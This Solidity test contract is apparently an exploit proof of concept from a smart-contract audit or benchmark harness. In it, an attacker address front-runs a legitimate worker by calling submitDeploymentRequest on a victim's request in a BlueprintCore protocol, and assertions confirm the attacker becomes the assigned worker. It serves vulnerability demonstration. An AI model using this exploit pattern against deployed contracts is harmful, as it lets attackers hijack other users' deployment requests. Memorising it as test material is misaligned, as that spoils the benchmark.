// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L04_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim = address(0xBEEF);
    address internal worker2 = address(0xCAFE);
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 project1 = bytes32(uint256(1));
        bytes32 project2 = bytes32(uint256(2));
        string memory proposal = "proposal";
        string memory serverURL = "https://example.com";

        bytes32 req1 = _createAgentRequest(project1, 1, proposal, serverURL);
        vm.prank(worker2);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (project1, req1))
        );
        assertTrue(okBefore, "before probe failed");

        bytes32 req2 = _createAgentRequest(project2, 2, proposal, serverURL);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(project2, req2);

        vm.prank(worker2);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (project2, req2))
        );
        assertFalse(okAfter, "after probe succeeded");

        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(req2);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "status not Pickup");
        assertEq(worker, attacker, "worker not attacker");
    }

    function _createAgentRequest(
        bytes32 projectId_,
        uint256 tokenId,
        string memory proposal,
        string memory serverURL
    ) internal returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithNFT(projectId_, proposal, address(0), serverURL, tokenId);
    }
}
